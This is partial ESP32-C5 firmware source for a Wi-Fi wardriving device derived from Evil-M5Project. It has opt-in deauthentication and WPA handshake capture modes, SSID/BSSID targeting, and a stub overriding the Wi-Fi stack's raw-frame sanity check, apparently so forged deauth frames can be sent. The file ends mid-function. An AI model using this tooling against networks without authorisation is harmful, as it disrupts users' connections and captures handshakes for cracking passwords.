/*---------------------------------------------------------------------
  Scout Cap ESP32-C5 Firmware (v1.1.0)
  Based on 7h30th3r0n3/Evil-M5Project slave_unified_C5.ino (MIT License)

  Modes:
    - WARD   : high-speed dual-band bitmap scan -> paced ESP-NOW AP info (safe default)
    - DEAUTH : scan + optional deauth (opt-in via explicit command)
    - MULTI  : channel-hopping deauth + handshake capture -> ESP-NOW fragments

  Control via native USB-CDC Serial (CDCOnBoot=cdc) and UART1 (RX=GPIO6,
  TX=GPIO7 Hi-Z silent by default, woken on demand by valid host command).
---------------------------------------------------------------------*/

// ─────────────────────────────────────────────
// 1. INCLUDES
// ─────────────────────────────────────────────
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_now.h>
#include "Adafruit_NeoPixel.h"
#include <esp_wifi_types.h>
#include <stdarg.h>
#include <errno.h>
#include <stdlib.h>
#include <Preferences.h>


// ─────────────────────────────────────────────
// 2. HARDWARE DEFINES & FIRMWARE METADATA
// ─────────────────────────────────────────────
static const char   *kScoutCapFwVersion = "1.1.0";
static const uint8_t kScoutCapNvsSchema = 1;
static const char   *kScoutCapBrand      = "PINGEQUA";
static const char   *kScoutCapProduct    = "Scout Cap";
static const char   *kScoutCapDeviceId   = "scout-cap";
static const char   *kScoutCapHardware   = "ESP32-C5HF4-4MB";
static const char   *kScoutCapHwRev      = "V1.7";
static const char   *kScoutCapFlashUrl   = "https://flash.pingequa.com/devices/scout-cap";
static const char   *kScoutCapSupportUrl = "https://www.pingequa.com";

static const int RX_PIN = 6;
static const int TX_PIN = 7;

// Scout Cap has no WS2812 LED; GPIO27 (strapping pin) is intentionally untouched.
#define LED_PIN -1

#define C_OFF    0
#define C_CYAN   Adafruit_NeoPixel::Color(0, 255, 255)
#define C_BLUE   Adafruit_NeoPixel::Color(0, 0, 100)
#define C_GREEN  Adafruit_NeoPixel::Color(0, 255, 0)
#define C_YELLOW Adafruit_NeoPixel::Color(255, 255, 0)
#define C_RED    Adafruit_NeoPixel::Color(255, 0, 0)
#define C_WHITE  Adafruit_NeoPixel::Color(255, 255, 255)

static bool ledEnabled = false;


// ─────────────────────────────────────────────
// 3. SERIAL FRAMED COMMAND STRUCT
// ─────────────────────────────────────────────
struct CmdFrame {
  bool    framed  = false;
  String  type;
  uint8_t seq     = 0;
  String  payload;
};


// ─────────────────────────────────────────────
// 4. ESP-NOW STRUCTS & CONSTANTS
// ─────────────────────────────────────────────

/* AP payload for wardriving */
typedef struct __attribute__((packed)) {
  char    bssid[64];
  char    ssid[32];
  char    encryptionType[16];
  int32_t channel;
  int32_t rssi;
  int     boardID;
} struct_message;
static_assert(sizeof(struct_message) == 124, "struct_message must stay 124B aligned with Evil-Cardputer");

// Fragmented frame types (MULTI mode)
#define MAX_FRAME_SIZE      2346
#define ESPNOW_MAX_DATA_LEN 250
#define MAX_FRAGMENT_SIZE   (ESPNOW_MAX_DATA_LEN - 5)
#define FRAGMENT_QUEUE_SIZE 20

typedef struct {
  uint16_t frame_len;
  uint8_t  fragment_number;
  bool     last_fragment;
  uint8_t  boardID;
  uint8_t  frame[MAX_FRAGMENT_SIZE];
} wifi_frame_fragment_t;

typedef struct {
  uint8_t data[ESPNOW_MAX_DATA_LEN];
  size_t  len;
} fragment_queue_item_t;


// ─────────────────────────────────────────────
// 5. GLOBAL VARIABLES
// ─────────────────────────────────────────────

// --- Serial routing ---
enum CmdOrigin : uint8_t { ORIGIN_USB = 0, ORIGIN_UART = 1 };

HardwareSerial SerialUART(1);
static String serialLineUsb, serialLineUart;
static bool   serialUartDiscardLine = false;
static bool   uartTxAttached        = false;
static bool   uartReplyEnabled      = false;
static unsigned long t_lastUartCmdMs = 0;
static const unsigned long kUartTxIdleTimeoutMs = 30000UL;
static const size_t        kMaxSerialLineLen    = 256;
static Preferences prefs;

// --- Feature flags (Scout Cap safe passive Wardriving defaults) ---
static bool wardEnabled            = true;   // Safe passive Wardriving default
static bool scanRunning            = true;
static bool deauthEnabled          = false;
static bool sniffEnabled           = false;  // Promiscuous capture after deauth
static bool sniffSendEspNowEnabled = false;  // Send captured frames via ESP-NOW
static bool manualScanPending      = false;

// --- Timing ---
static unsigned long scanInterval    = 1;
static unsigned long historyReset    = 1;
static unsigned long wardHistoryReset = 15000;
static unsigned long sniffTimeoutMs  = 1500;
static unsigned long t_lastScan      = 0;
static unsigned long t_lastClear     = 0;
static unsigned long t_lastClearWard = 0;

// --- High-speed Wardriving engine (v1.1.0) ---
enum WardScanMode : uint8_t { WARD_SCAN_FAST = 0, WARD_SCAN_FULL = 1 };
static WardScanMode wardScanMode      = WARD_SCAN_FAST;
static uint16_t     wardActiveMinMs   = 30;   // Active channel min dwell (ms)
static uint16_t     wardActiveMaxMs   = 85;   // Active channel max dwell (ms)
static uint16_t     wardPassiveMs     = 120;  // Passive/DFS dwell (ms, >= 1 Beacon 102.4ms)
static uint16_t     wardTxPaceMs      = 18;   // Inter-frame pacing for ADV sync SD write
static uint8_t      wardRssiDeltaDb   = 8;    // Early re-report if RSSI improves >= +8 dB
static const uint32_t kWardRssiBoostMinGapMs = 3000UL;
static const uint32_t kDfsHotTtlMs           = 300000UL; // 5-min hot promotion for 5G ch100-144
static const size_t   kDfsLowFreqCount       = 12;       // ch 100,104,...,144
static const uint8_t  kMaxFastDfsPerBatch    = 4;        // Cap DFS batch <= 4*120ms = 480ms (< jig 1600ms PING timeout)
static uint32_t     dfsHotLastSeenMs[kDfsLowFreqCount] = {0};
static bool         dfsHotActive[kDfsLowFreqCount]     = {false};
static size_t       dfsHotCursor      = 0;
static size_t       dfsColdCursor     = 0;
static uint8_t      wardBatchStep     = 0;
static uint32_t     wardCycleStartMs  = 0;
static uint32_t     lastWardCycleMs   = 0;
static uint32_t     apSentTotal       = 0;
static uint32_t     gWardStateEpoch   = 0;
static volatile bool wardTxDone       = false;
static volatile bool wardTxOk         = false;
static const uint16_t kWardScanBufCap = 64;
static wifi_ap_record_t gWardScanBuf[kWardScanBufCap];
static uint8_t      gWardTxIndices[kWardScanBufCap];

// --- Band / Channel management ---
enum BandMode : uint8_t { BAND_ALL, BAND_2G, BAND_5G };
static BandMode bandMode = BAND_ALL;

static const uint8_t channelList2g[] = {
  1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13
};
static const uint8_t channelList5g[] = {
  36, 40, 44, 48, 52, 56, 60, 64,
  100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144,
  149, 153, 157, 161, 165
};

static const size_t MAX_CHANNELS = 64;
static uint8_t  activeChannels[MAX_CHANNELS];
static size_t   activeChannelCount = 0;
static size_t   channelIndex       = 0;

// --- AP scan results ---
static const size_t MAX_APS = 60;

struct ApInfo {
  char          ssid[33];  // kMaxSsidLen + 1
  uint8_t       bssid[6];
  int32_t       rssi;
  uint8_t       channel;
  wifi_auth_mode_t auth;
};
static const size_t kMaxSsidLen = 32;

static ApInfo lastScan[MAX_APS];
static size_t lastScanCount = 0;
static unsigned long lastScanMs = 0;

static ApInfo refScan[MAX_APS];
static size_t refScanCount = 0;
static unsigned long refScanMs = 0;

// --- Target filtering ---
static const size_t MAX_TARGET_SSIDS  = 8;
static const size_t MAX_TARGET_BSSIDS = 16;

static bool   targetSSIDSet   = false;
static bool   targetBSSIDSet  = false;
static String targetSSIDs[MAX_TARGET_SSIDS];
static size_t targetSSIDCount = 0;
static uint8_t targetBSSID[6];
static uint8_t targetBSSIDList[MAX_TARGET_BSSIDS][6];
static size_t  targetBSSIDCount = 0;

// --- MAC history (wardriving sliding-TTL dedup, 512 static slots) ---
#define MAC_HISTORY_LEN 512
struct WardCacheEntry {
  uint8_t  bssid[6];
  int8_t   lastRssi;
  uint8_t  used;
  uint32_t lastSentMs;
};
static WardCacheEntry wardCache[MAC_HISTORY_LEN];

// --- MAC history (deauth dedup) ---
#define MAC_HISTORY_LEN_DEAUTH 1
struct mac_addr_deauth { uint8_t b[6]; };
static mac_addr_deauth mac_history_deauth[MAC_HISTORY_LEN_DEAUTH];
static uint8_t         mac_cursor_deauth = 0;

// --- ESP-NOW generic ---
static uint8_t espNowPeerMac[6]   = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
static uint8_t espNowChannel      = 1;
static bool    espNowReady        = false;
static bool    espNowInited       = false;
static const uint8_t kEspNowTxChannel = 1; // Always TX on ch1 (2.4 GHz)
esp_now_peer_info_t peerInfo = {};

// --- MULTI mode: channel hopping ---
static uint8_t channelsToHop[] = {
  1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13,
  36, 40, 44, 48, 52, 56, 60, 64,
  100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144,
  149, 153, 157, 161, 165
};
static size_t  NUM_HOP_CHANNELS  = sizeof(channelsToHop) / sizeof(channelsToHop[0]);
static size_t  currentHopIndex   = 0;
static uint8_t broadcastAddress[] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
static uint8_t BOARD_ID           = 1;

// --- MULTI mode: fragment queue ---
static fragment_queue_item_t fragmentQueue[FRAGMENT_QUEUE_SIZE];
static int           fragmentQueueStart       = 0;
static int           fragmentQueueEnd         = 0;
static volatile bool isSending                = false;
static volatile bool waitingForSendCompletion = false;
static volatile bool fragTxDone               = false;

// --- MULTI mode: handshake capture state ---
static volatile bool firstEAPOLCaptured  = false;
static volatile bool beaconCaptured      = false;
static volatile bool allFramesCollected  = false;
static uint8_t apBSSID[6];
static uint8_t eapolFrames[4][MAX_FRAME_SIZE];
static int     eapolFrameLengths[4];
static int     eapolFramesCaptured = 0;
static uint8_t beaconFrame[MAX_FRAME_SIZE];
static int     beaconFrameLength   = 0;


// ─────────────────────────────────────────────
// 5b. PERSISTENT STATE (NVS)
// ─────────────────────────────────────────────
static void saveState();
static void loadState();
static void resetState();
static void resetActiveChannels();

static void saveState() {
  if (!prefs.begin("slaveState", false)) {
    outPrintln("ERR: NVS open failed (write)");
    return;
  }
  // Schema version tag (distinguishes Scout Cap NVS from upstream/legacy NVS)
  prefs.putUChar("scSchema", kScoutCapNvsSchema);
  // Feature flags
  prefs.putBool("wardEn", wardEnabled);
  prefs.putBool("scanRun", scanRunning);
  prefs.putBool("deauthEn", deauthEnabled);
  prefs.putBool("sniffEn", sniffEnabled);
  prefs.putBool("sniffSendEn", sniffSendEspNowEnabled);
  prefs.putBool("ledEn", ledEnabled);
  // Timings
  prefs.putULong("scanIntv", scanInterval);
  prefs.putULong("sniffTout", sniffTimeoutMs);
  prefs.putULong("wardHistRst", wardHistoryReset);
  prefs.putULong("histRst", historyReset);
  prefs.putUChar("scanMode", (uint8_t)wardScanMode);
  prefs.putUShort("dwellMin", wardActiveMinMs);
  prefs.putUShort("dwellMax", wardActiveMaxMs);
  prefs.putUShort("dwellPas", wardPassiveMs);
  prefs.putUShort("txPaceMs", wardTxPaceMs);
  prefs.putUChar("rssiDelta", wardRssiDeltaDb);
  // Band & channels
  prefs.putUChar("bandMode", (uint8_t)bandMode);
  prefs.putULong("actChanCnt", (uint32_t)activeChannelCount);
  prefs.putBytes("actChans", activeChannels, activeChannelCount);
  // Target SSIDs
  prefs.putBool("tgtSsidSet", targetSSIDSet);
  prefs.putUChar("tgtSsidCnt", (uint8_t)targetSSIDCount);
  if (targetSSIDCount > 0) {
    uint8_t buf[MAX_TARGET_SSIDS * (kMaxSsidLen + 1)];
    size_t pos = 0;
    for (size_t i = 0; i < targetSSIDCount; ++i) {
      size_t len = targetSSIDs[i].length();
      if (len > kMaxSsidLen) len = kMaxSsidLen;
      memcpy(buf + pos, targetSSIDs[i].c_str(), len);
      pos += len;
      buf[pos++] = '\0';
    }
    prefs.putBytes("tgtSsids", buf, pos);
  } else {
    prefs.remove("tgtSsids");
  }
  // Target BSSIDs
  prefs.putBool("tgtBssidSet", targetBSSIDSet);
  prefs.putBytes("tgtBssid", targetBSSID, 6);
  prefs.putUChar("tgtBssidCnt", (uint8_t)targetBSSIDCount);
  if (targetBSSIDCount > 0) {
    prefs.putBytes("tgtBssidLst", (const uint8_t *)targetBSSIDList, targetBSSIDCount * 6);
  } else {
    prefs.remove("tgtBssidLst");
  }
  prefs.end();
}

static void loadState() {
  if (!prefs.begin("slaveState", true)) {
    // First boot or erased NVS — apply safe defaults and persist scSchema=1
    resetState();
    return;
  }
  uint8_t schema = prefs.getUChar("scSchema", 0);
  if (schema != kScoutCapNvsSchema) {
    // Upstream / legacy NVS detected — reset to Scout Cap safe passive defaults
    prefs.end();
    resetState();
    return;
  }
  // Feature flags
  wardEnabled            = prefs.getBool("wardEn", true);
  scanRunning            = prefs.getBool("scanRun", true);
  deauthEnabled          = prefs.getBool("deauthEn", false);
  sniffEnabled           = prefs.getBool("sniffEn", false);
  sniffSendEspNowEnabled = prefs.getBool("sniffSendEn", false);
  ledEnabled             = prefs.getBool("ledEn", false);
  // Timings & v1.1.0 scan engine parameters
  scanInterval     = prefs.getULong("scanIntv", 1);
  sniffTimeoutMs   = prefs.getULong("sniffTout", 1500);
  if (sniffTimeoutMs < 100UL) sniffTimeoutMs = 100UL;
  else if (sniffTimeoutMs > 60000UL) sniffTimeoutMs = 60000UL;
  wardHistoryReset = prefs.getULong("wardHistRst", 15000);
  if (wardHistoryReset > 3600000UL) wardHistoryReset = 3600000UL;
  historyReset     = prefs.getULong("histRst", 1);
  uint8_t sm       = prefs.getUChar("scanMode", (uint8_t)WARD_SCAN_FAST);
  wardScanMode     = (sm <= (uint8_t)WARD_SCAN_FULL) ? (WardScanMode)sm : WARD_SCAN_FAST;
  uint16_t dMin    = prefs.getUShort("dwellMin", 30);
  uint16_t dMax    = prefs.getUShort("dwellMax", 85);
  uint16_t dPas    = prefs.getUShort("dwellPas", 120);
  uint16_t txP     = prefs.getUShort("txPaceMs", 18);
  uint8_t  rDel    = prefs.getUChar("rssiDelta", 8);
  if (dMin < 10) dMin = 10; else if (dMin > 500) dMin = 500;
  if (dMax < dMin) dMax = dMin; if (dMax < 20) dMax = 20; else if (dMax > 1000) dMax = 1000;
  if (dPas < 50) dPas = 50; else if (dPas > 1000) dPas = 1000;
  if (txP > 100) txP = 100;
  if (rDel > 40) rDel = 40;
  wardActiveMinMs  = dMin;
  wardActiveMaxMs  = dMax;
  wardPassiveMs    = dPas;
  wardTxPaceMs     = txP;
  wardRssiDeltaDb  = rDel;
  // Band & channels
  uint8_t bm = prefs.getUChar("bandMode", 0);
  bandMode = (bm <= 2) ? (BandMode)bm : BAND_ALL;
  activeChannelCount = (size_t)prefs.getULong("actChanCnt", 0);
  if (activeChannelCount > MAX_CHANNELS) activeChannelCount = MAX_CHANNELS;
  if (activeChannelCount > 0) {
    size_t read = prefs.getBytes("actChans", activeChannels, activeChannelCount);
    if (read != activeChannelCount) activeChannelCount = 0;
  }
  if (activeChannelCount == 0) {
    prefs.end();
    resetActiveChannels();
    prefs.begin("slaveState", true);
  }
  channelIndex = 0;
  // Target SSIDs
  targetSSIDSet   = prefs.getBool("tgtSsidSet", false);
  targetSSIDCount = prefs.getUChar("tgtSsidCnt", 0);
  if (targetSSIDCount > MAX_TARGET_SSIDS) targetSSIDCount = MAX_TARGET_SSIDS;
  if (targetSSIDCount > 0) {
    uint8_t buf[MAX_TARGET_SSIDS * (kMaxSsidLen + 1)];
    size_t blobLen = prefs.getBytes("tgtSsids", buf, sizeof(buf));
    size_t idx = 0;
    for (size_t i = 0; i < targetSSIDCount && idx < blobLen; ++i) {
      const char *start = (const char *)(buf + idx);
      size_t slen = strnlen(start, blobLen - idx);
      targetSSIDs[i] = String(start);
      idx += slen + 1;
    }
  } else {
    targetSSIDSet = false;
  }
  // Target BSSIDs
  targetBSSIDSet   = prefs.getBool("tgtBssidSet", false);
  prefs.getBytes("tgtBssid", targetBSSID, 6);
  targetBSSIDCount = prefs.getUChar("tgtBssidCnt", 0);
  if (targetBSSIDCount > MAX_TARGET_BSSIDS) targetBSSIDCount = MAX_TARGET_BSSIDS;
  if (targetBSSIDCount > 0) {
    size_t read = prefs.getBytes("tgtBssidLst", (uint8_t *)targetBSSIDList, targetBSSIDCount * 6);
    if (read != targetBSSIDCount * 6) targetBSSIDCount = 0;
  }
  prefs.end();
}

static void resetState() {
  if (prefs.begin("slaveState", false)) {
    prefs.clear();
    prefs.end();
  }
  // Reset all RAM to Scout Cap safe passive defaults
  wardEnabled            = true;
  scanRunning            = true;
  deauthEnabled          = false;
  sniffEnabled           = false;
  sniffSendEspNowEnabled = false;
  ledEnabled             = false;
  scanInterval           = 1;
  sniffTimeoutMs         = 1500;
  wardHistoryReset       = 15000;
  historyReset           = 1;
  wardScanMode           = WARD_SCAN_FAST;
  wardActiveMinMs        = 30;
  wardActiveMaxMs        = 85;
  wardPassiveMs          = 120;
  wardTxPaceMs           = 18;
  wardRssiDeltaDb        = 8;
  memset(dfsHotActive, 0, sizeof(dfsHotActive));
  memset(dfsHotLastSeenMs, 0, sizeof(dfsHotLastSeenMs));
  dfsHotCursor           = 0;
  dfsColdCursor          = 0;
  wardBatchStep          = 0;
  wardCycleStartMs       = 0;
  lastWardCycleMs        = 0;
  apSentTotal            = 0;
  gWardStateEpoch++;
  bandMode               = BAND_ALL;
  espNowChannel          = 1;
  targetSSIDSet          = false;
  targetBSSIDSet         = false;
  targetSSIDCount        = 0;
  targetBSSIDCount       = 0;
  memset(targetBSSID, 0, 6);
  resetActiveChannels();
  memset(wardCache, 0, sizeof(wardCache));
  saveState();
}


// ─────────────────────────────────────────────
// 6. FORWARD DECLARATIONS
// ─────────────────────────────────────────────
static void maybeSniffHandshakeAfterDeauth(bool didDeauth, uint8_t ch);
static void sendEvt(const CmdFrame &cmd, const String &type, const String &payload);
static void sendListFramed(const CmdFrame &cmd);
static void dispatchCapturedHandshake(uint8_t captureCh);
static void updateBandModeFromActiveChannels();
static void uartTxAttach();
static void uartTxDetach();
static void uartTxPollIdle();
static void clear_mac_history();
static void readSerialLines();
static void onDataSent(const wifi_tx_info_t *, esp_now_send_status_t status);


// ─────────────────────────────────────────────
// 7. LED HELPERS (no-op on Scout Cap; GPIO27 untouched)
// ─────────────────────────────────────────────
inline void setLed(uint32_t) {}
inline void flashLed(uint32_t, uint16_t) {}


// ─────────────────────────────────────────────
// 8. SERIAL ROUTING & ON-DEMAND UART1 TX (GPIO7 Hi-Z BY DEFAULT)
// ─────────────────────────────────────────────
static void uartTxAttach() {
  if (uartTxAttached) return;
  if (!SerialUART.setPins(RX_PIN, TX_PIN)) return;
  delayMicroseconds(200);
  uartTxAttached = true;
}

static void uartTxDetach() {
  if (!uartTxAttached) return;
  SerialUART.flush(true);
  pinMode(TX_PIN, INPUT);  // Detaches UART1 TX via periman while keeping RX(GPIO6) active
  uartTxAttached = false;
}

static void uartTxPollIdle() {
  if (uartTxAttached && !uartReplyEnabled) {
    if (millis() - t_lastUartCmdMs >= kUartTxIdleTimeoutMs) {
      uartTxDetach();
    }
  }
}

static inline bool shouldWriteUart() {
  if (!uartReplyEnabled) return false;
  if (!uartTxAttached) uartTxAttach();
  return uartTxAttached;
}

static void outPrint(const String &v)        { Serial.print(v);   if (shouldWriteUart()) SerialUART.print(v);   }
static void outPrint(const char *v)          { Serial.print(v);   if (shouldWriteUart()) SerialUART.print(v);   }
static void outPrint(char v)                 { Serial.print(v);   if (shouldWriteUart()) SerialUART.print(v);   }
static void outPrint(int v)                  { Serial.print(v);   if (shouldWriteUart()) SerialUART.print(v);   }
static void outPrint(unsigned int v)         { Serial.print(v);   if (shouldWriteUart()) SerialUART.print(v);   }
static void outPrint(long v)                 { Serial.print(v);   if (shouldWriteUart()) SerialUART.print(v);   }
static void outPrint(unsigned long v)        { Serial.print(v);   if (shouldWriteUart()) SerialUART.print(v);   }
static void outPrintln()                     { Serial.println();  if (shouldWriteUart()) SerialUART.println();  }
static void outPrintln(const String &v)      { Serial.println(v); if (shouldWriteUart()) SerialUART.println(v); }
static void outPrintln(const char *v)        { Serial.println(v); if (shouldWriteUart()) SerialUART.println(v); }
static void outPrintln(int v)                { Serial.println(v); if (shouldWriteUart()) SerialUART.println(v); }
static void outPrintln(unsigned int v)       { Serial.println(v); if (shouldWriteUart()) SerialUART.println(v); }
static void outPrintln(long v)               { Serial.println(v); if (shouldWriteUart()) SerialUART.println(v); }
static void outPrintln(unsigned long v)      { Serial.println(v); if (shouldWriteUart()) SerialUART.println(v); }

static void outPrintf(const char *fmt, ...) {
  char buf[256];
  va_list ap;
  va_start(ap, fmt);
  vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  outPrint(buf);
}


// ─────────────────────────────────────────────
// 9. UTILITY / MISC HELPERS
// ─────────────────────────────────────────────
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t, int32_t) {
  return (arg == 31337) ? 1 : 0;
}

static void setBandForChannel(uint8_t ch) {
  esp_wifi_set_band((ch <= 14) ? WIFI_BAND_2G : WIFI_BAND_5G);
}

static bool parseMac(const String &s, uint8_t out[6]) {
  int v[6];
  if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x",
             &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)v[i];
  return true;
}

static bool parseStrictInt(const String &raw, long &outVal) {
  String s = raw;
  s.trim();
  if (s.length() == 0) return false;
  const char *p = s.c_str();
  size_t idx = 0;
  if (p[idx] == '+' || p[idx] == '-') idx++;
  if (p[idx] == '\0') return false;
  for (; p[idx] != '\0'; ++idx) {
    if (p[idx] < '0' || p[idx] > '9') return false;
  }
  char *endPtr = nullptr;
  errno = 0;
  long v = strtol(p, &endPtr, 10);
  if (errno != 0 || endPtr == p || *endPtr != '\0') return false;
  outVal = v;
  return true;
}

static void sanitizeSsid(const uint8_t *raw, char *out, size_t outCap) {
  if (outCap == 0) return;
  size_t maxLen = outCap - 1;
  size_t i = 0;
  for (; i < maxLen && raw[i] != '\0'; ++i) {
    uint8_t c = raw[i];
    if (c < 0x20 || c == 0x7F || c == '|') {
      out[i] = ' ';
    } else {
      out[i] = (char)c;
    }
  }
  out[i] = '\0';
}

static const char *security_to_string(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN:           return "OPEN";
    case WIFI_AUTH_WEP:            return "WEP";
    case WIFI_AUTH_WPA_PSK:        return "WPA_PSK";
    case WIFI_AUTH_WPA2_PSK:       return "WPA2_PSK";
    case WIFI_AUTH_WPA_WPA2_PSK:   return "WPA/WPA2_PSK";
    case WIFI_AUTH_WPA2_ENTERPRISE:return "WPA2_ENTERPRISE";
    case WIFI_AUTH_WPA3_PSK:       return "WPA3_PSK";
    default:                       return "UNKNOWN";
  }
}

static String authToShortString(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN:           return "Open";
    case WIFI_AUTH_WEP:            return "WEP";
    case WIFI_AUTH_WPA_PSK:        return "WPA";
    case WIFI_AUTH_WPA2_PSK:       return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK:   return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE:return "WPA2Ent";
    case WIFI_AUTH_WPA3_PSK:       return "WPA3";
    default:                       return "Unknown";
  }
}

static bool mac_cmp(const uint8_t *a, const uint8_t *b) {
  return memcmp(a, b, 6) == 0;
}


// ─────────────────────────────────────────────
// 10. MAC HISTORY  (wardriving sliding-TTL dedup)
// ─────────────────────────────────────────────
static int8_t clampRssiI8(int32_t rssi) {
  if (rssi < -127) return -127;
  if (rssi > 0)    return 0;
  return (int8_t)rssi;
}

static bool shouldSendWardAp(const uint8_t *mac, int32_t rssi, uint32_t nowMs) {
  if (wardHistoryReset == 0) return true;
  for (size_t i = 0; i < MAC_HISTORY_LEN; ++i) {
    if (wardCache[i].used && memcmp(wardCache[i].bssid, mac, 6) == 0) {
      uint32_t elapsed = nowMs - wardCache[i].lastSentMs;
      if (elapsed >= wardHistoryReset) return true;
      if (wardRssiDeltaDb > 0
          && elapsed >= kWardRssiBoostMinGapMs
          && rssi >= (int32_t)wardCache[i].lastRssi + (int32_t)wardRssiDeltaDb) {
        return true;
      }
      return false;
    }
  }
  return true;
}

static void recordWardApSent(const uint8_t *mac, int32_t rssi, uint32_t nowMs) {
  size_t freeIdx   = MAC_HISTORY_LEN;
  size_t oldestIdx = 0;
  uint32_t maxAge  = 0;
  for (size_t i = 0; i < MAC_HISTORY_LEN; ++i) {
    if (wardCache[i].used) {
      if (memcmp(wardCache[i].bssid, mac, 6) == 0) {
        wardCache[i].lastSentMs = nowMs;
        wardCache[i].lastRssi   = clampRssiI8(rssi);
        return;
      }
      uint32_t age = nowMs - wardCache[i].lastSentMs;
      if (age >= maxAge) {
        maxAge    = age;
        oldestIdx = i;
      }
    } else if (freeIdx == MAC_HISTORY_LEN) {
      freeIdx = i;
    }
  }
  size_t slot = (freeIdx < MAC_HISTORY_LEN) ? freeIdx : oldestIdx;
  memcpy(wardCache[slot].bssid, mac, 6);
  wardCache[slot].lastRssi   = clampRssiI8(rssi);
  wardCache[slot].used       = 1;
  wardCache[slot].lastSentMs = nowMs;
}

static void save_mac(const uint8_t *mac) {
  recordWardApSent(mac, -90, millis());
}
static bool already_seen(const uint8_t *mac) {
  return !shouldSendWardAp(mac, -127, millis());
}
static void clear_mac_history() {
  memset(wardCache, 0, sizeof(wardCache));
}

// --- MAC history (deauth dedup) ---
static void save_mac_deauth(const uint8_t *mac) {
  memcpy(mac_history_deauth[mac_cursor_deauth].b, mac, 6);
  mac_cursor_deauth = (mac_cursor_deauth + 1) % MAC_HISTORY_LEN_DEAUTH;
}
static bool already_seen_deauth(const uint8_t *mac) {
  for (uint8_t i = 0; i < MAC_HISTORY_LEN_DEAUTH; ++i)
    if (!memcmp(mac, mac_history_deauth[i].b, 6)) return true;
  return false;
}
static void clear_mac_history_deauth() {
  memset(mac_history_deauth, 0, sizeof(mac_history_deauth));
  mac_cursor_deauth = 0;
}


// ─────────────────────────────────────────────
// 11. CHANNEL MANAGEMENT
// ─────────────────────────────────────────────
static bool isAllowed2g(uint8_t ch) {
  for (size_t i = 0; i < sizeof(channelList2g); ++i)
    if (channelList2g[i] == ch) return true;
  return false;
}
static bool isAllowed5g(uint8_t ch) {
  for (size_t i = 0; i < sizeof(channelList5g); ++i)
    if (channelList5g[i] == ch) return true;
  return false;
}
static bool isAllowedByBand(uint8_t ch) {
  if (bandMode == BAND_2G) return isAllowed2g(ch);
  if (bandMode == BAND_5G) return isAllowed5g(ch);
  return isAllowed2g(ch) || isAllowed5g(ch);
}
static bool channelInActive(uint8_t ch) {
  for (size_t i = 0; i < activeChannelCount; ++i)
    if (activeChannels[i] == ch) return true;
  return false;
}
static void addActiveChannel(uint8_t ch) {
  if (activeChannelCount >= MAX_CHANNELS) return;
  if (!isAllowedByBand(ch)) return;
  if (!channelInActive(ch)) activeChannels[activeChannelCount++] = ch;
}
static void resetActiveChannels() {
  activeChannelCount = 0;
  channelIndex = 0;
  wardBatchStep = 0;
  dfsColdCursor = 0;
  if (bandMode == BAND_ALL || bandMode == BAND_2G)
    for (size_t i = 0; i < sizeof(channelList2g) && activeChannelCount < MAX_CHANNELS; ++i)
      activeChannels[activeChannelCount++] = channelList2g[i];
  if (bandMode == BAND_ALL || bandMode == BAND_5G)
    for (size_t i = 0; i < sizeof(channelList5g) && activeChannelCount < MAX_CHANNELS; ++i)
      activeChannels[activeChannelCount++] = channelList5g[i];
}
static void addChannelsFromList(const String &list, bool replaceAll) {
  if (replaceAll) { activeChannelCount = 0; channelIndex = 0; wardBatchStep = 0; dfsColdCursor = 0; }
  String tmp = list;
  tmp.replace(" ", "");
  while (tmp.length() > 0) {
    int    comma = tmp.indexOf(',');
    String tok   = (comma >= 0) ? tmp.substring(0, comma) : tmp;
    tmp = (comma >= 0) ? tmp.substring(comma + 1) : "";
    int dash = tok.indexOf('-');
    int start = 0, end = 0;
    if (dash >= 0) {
      start = tok.substring(0, dash).toInt();
      end   = tok.substring(dash + 1).toInt();
    } else {
      start = end = tok.toInt();
    }
    if (start <= 0 || end <= 0) continue;
    if (end < start) { int t = start; start = end; end = t; }
    for (int ch = start; ch <= end; ++ch) addActiveChannel((uint8_t)ch);
  }
  if (activeChannelCount == 0) resetActiveChannels();
}
static void updateBandModeFromActiveChannels() {
  bool has2g = false, has5g = false;
  for (size_t i = 0; i < activeChannelCount; ++i) {
    if (activeChannels[i] <= 14) has2g = true;
    else                         has5g = true;
  }
  if      (has2g && has5g)  bandMode = BAND_ALL;
  else if (has2g)           bandMode = BAND_2G;
  else if (has5g)           bandMode = BAND_5G;
}


// ─────────────────────────────────────────────
// 12. TARGET FILTERING
// ─────────────────────────────────────────────
static bool targetMatch(const String &ssid, const uint8_t *bssid) {
  if (targetBSSIDCount > 0) {
    for (size_t i = 0; i < targetBSSIDCount; ++i)
      if (!memcmp(bssid, targetBSSIDList[i], 6)) return true;
    return false;
  }
  if (targetSSIDSet) {
    bool ok = false;
    for (size_t i = 0; i < targetSSIDCount; ++i)
      if (ssid == targetSSIDs[i]) { ok = true; break; }
    if (!ok) return false;
  }
  if (targetBSSIDSet && memcmp(bssid, targetBSSID, 6) != 0) return false;
  return true;
}

static void setTargetSsidsFromCsv(const String &csv) {
  targetSSIDCount = 0;
  String tmp = csv;
  while (tmp.length() > 0 && targetSSIDCount < MAX_TARGET_SSIDS) {
    int    comma = tmp.indexOf(',');
    String tok   = (comma >= 0) ? tmp.substring(0, comma) : tmp;
    tmp = (comma >= 0) ? tmp.substring(comma + 1) : "";
    tok.trim();
    if (tok.length() == 0) continue;
    targetSSIDs[targetSSIDCount++] = tok;
  }
  targetSSIDSet = (targetSSIDCount > 0);
}

static void setChannelsFromRefScanForSsidList() {
  if (refScanCount == 0 || !targetSSIDSet || targetSSIDCount == 0) return;
